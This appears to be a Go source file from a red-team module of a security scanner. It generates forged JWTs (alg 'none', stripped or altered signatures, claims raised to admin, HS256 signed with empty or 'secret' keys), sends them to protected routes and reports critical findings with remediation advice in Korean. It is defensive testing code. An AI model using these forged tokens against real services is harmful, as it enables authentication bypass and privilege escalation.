package redteam

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"

	"github.com/seraphicness/secgate/internal/core"
)

func decodeSegment(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(strings.TrimRight(s, "="))
}

func encodeSegment(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

// variant is one token made from a real one without the key.
type variant struct {
	id    string
	title string
	token string
}

// trivialKeys are tried as HMAC keys: a server that signs with one of them lets anyone mint tokens.
var trivialKeys = []string{"", "secret"}

// privileged are claim names whose raising is tried under the old signature.
var privileged = []string{"role", "roles", "admin", "is_admin", "isAdmin", "scope", "sub"}

// variants returns the forged tokens for a token. It returns nil when the token cannot be read.
func variants(tok string) []variant {
	parts := strings.Split(tok, ".")
	if len(parts) != 3 {
		return nil
	}
	headerRaw, err1 := decodeSegment(parts[0])
	payloadRaw, err2 := decodeSegment(parts[1])
	var header, payload map[string]any
	if err1 != nil || err2 != nil || json.Unmarshal(headerRaw, &header) != nil || json.Unmarshal(payloadRaw, &payload) != nil {
		return nil
	}
	with := func(h map[string]any, changes map[string]any) string {
		c := map[string]any{}
		for k, v := range h {
			c[k] = v
		}
		for k, v := range changes {
			c[k] = v
		}
		b, _ := json.Marshal(c)
		return encodeSegment(b)
	}
	var out []variant
	for _, alg := range []string{"none", "None", "NONE"} {
		out = append(out, variant{"rt.authn.jwt.alg-none", fmt.Sprintf("서명 없는 토큰(alg=%s)이 통과해요", alg),
			with(header, map[string]any{"alg": alg}) + "." + parts[1] + "."})
	}
	out = append(out, variant{"rt.authn.jwt.no-signature", "서명을 지운 토큰이 통과해요", parts[0] + "." + parts[1] + "."})
	if sig, err := decodeSegment(parts[2]); err == nil && len(sig) > 0 {
		sig[len(sig)/2] ^= 0x01
		out = append(out, variant{"rt.authn.jwt.bad-signature", "서명을 바꾼 토큰이 통과해요", parts[0] + "." + parts[1] + "." + encodeSegment(sig)})
	}
	// Claims changed under the old signature: the first privileged claim present is raised; when none is,
	// one is added.
	changed := false
	for _, k := range privileged {
		if v, ok := payload[k]; ok {
			payload2 := map[string]any{}
			for kk, vv := range payload {
				payload2[kk] = vv
			}
			payload2[k] = raise(v)
			b, _ := json.Marshal(payload2)
			out = append(out, variant{"rt.authn.jwt.claims-changed", fmt.Sprintf("서명을 그대로 두고 %s 클레임을 바꾼 토큰이 통과해요", k), parts[0] + "." + encodeSegment(b) + "." + parts[2]})
			changed = true
			break
		}
	}
	if !changed {
		payload2 := map[string]any{"admin": true}
		for kk, vv := range payload {
			payload2[kk] = vv
		}
		b, _ := json.Marshal(payload2)
		out = append(out, variant{"rt.authn.jwt.claims-changed", "서명을 그대로 두고 admin 클레임을 더한 토큰이 통과해요", parts[0] + "." + encodeSegment(b) + "." + parts[2]})
	}
	for _, key := range trivialKeys {
		h := with(header, map[string]any{"alg": "HS256"})
		mac := hmac.New(sha256.New, []byte(key))
		mac.Write([]byte(h + "." + parts[1]))
		name := "빈 키"
		if key != "" {
			name = fmt.Sprintf("뻔한 키(%q)", key)
		}
		out = append(out, variant{"rt.authn.jwt.weak-key", fmt.Sprintf("%s로 서명한 HS256 토큰이 통과해요", name), h + "." + parts[1] + "." + encodeSegment(mac.Sum(nil))})
	}
	return out
}

// raise returns a value that grants more than v, of the same shape.
func raise(v any) any {
	switch t := v.(type) {
	case bool:
		return true
	case string:
		if t == "admin" {
			return "superadmin"
		}
		return "admin"
	case []any:
		return append(append([]any{}, t...), "admin")
	case float64:
		return t + 1
	}
	return "admin"
}

// tokens runs rt.authn.jwt for every caller that holds a JWT.
func (a *attacker) tokens(ctx context.Context) error {
	for _, c := range a.callers {
		if c.jwt == "" {
			continue
		}
		if err := a.lock.Err(); err != nil {
			return err
		}
		method, path, rule, ok := a.probe(ctx, c)
		if !ok {
			a.gap(CheckJWT, "gap.redteam-jwt-probe", "identities."+c.name, c.name,
				"JWT 를 시험할 경로가 없어요",
				fmt.Sprintf("%s 의 토큰은 JWT 지만, 이 계정으로는 성공하고 인증 없이는 거절되는 GET 경로를 접근 규칙에서 찾지 못했어요. 변조한 토큰이 통과하는지 시험하지 않았어요.", c.name),
				"이 계정이 부를 수 있고 인증이 필요한 GET 경로를 access.rules 에 적어 주세요.")
			continue
		}
		vs := variants(c.jwt)
		if len(vs) == 0 {
			a.gap(CheckJWT, "gap.redteam-jwt-unreadable", "identities."+c.name, c.name,
				"JWT 를 읽을 수 없어 시험하지 못했어요", fmt.Sprintf("%s 의 토큰은 JWT 모양이지만 헤더나 내용이 JSON 이 아니에요.", c.name), "")
			continue
		}
		for _, v := range vs {
			a.env.Redactor.Add(v.token)
			w := a.send(ctx, method, path, c, v.token)
			switch w.outcome() {
			case allowed:
				a.finding(CheckJWT, v.id, core.SeverityCritical, method, path, rule, c.name+"|"+v.title,
					v.title,
					fmt.Sprintf("%s 의 토큰을 키 없이 바꾸어 %s %s 에 보냈더니 %s 를 받았어요. 같은 경로는 인증 없이 부르면 거절돼요. 서버가 토큰의 서명을 제대로 검사하지 않아요.", c.name, method, path, w),
					"서버가 허용하는 알고리즘을 하나로 고정하고(alg 헤더를 믿지 말고), 서명과 만료를 매번 검사하게 해 주세요. 서명 키는 길고 무작위여야 해요.",
					fmt.Sprintf("%s %s as %s with a forged token (%s) → %s", method, path, c.name, v.id, w))
			case unclear:
				a.res.Note("%s: 변조한 토큰(%s)에 %s 를 받아 판정하지 않았어요", c.name, v.id, w)
			}
		}
	}
	return a.lock.Err()
}

// probe finds a GET route the caller may call that refuses callers without credentials.
func (a *attacker) probe(ctx context.Context, c *caller) (method, path, route string, ok bool) {
	anon := a.callers[0]
	for _, rule := range a.env.Config.Access.Rules {
		m, p, _ := strings.Cut(rule.Route, " ")
		if (m != "GET" && m != "*") || strings.Contains(p, "*") || rule.Untested != "" || !allows(rule, c.role) || allows(rule, anonymous) {
			continue
		}
		filled, have := fill(p, c.vars)
		if !have {
			continue
		}
		if a.send(ctx, "GET", filled, c, "").outcome() != allowed {
			continue
		}
		if a.send(ctx, "GET", filled, anon, "").outcome() != refused {
			continue
		}
		return "GET", filled, rule.Route, true
	}
	return "", "", "", false
}
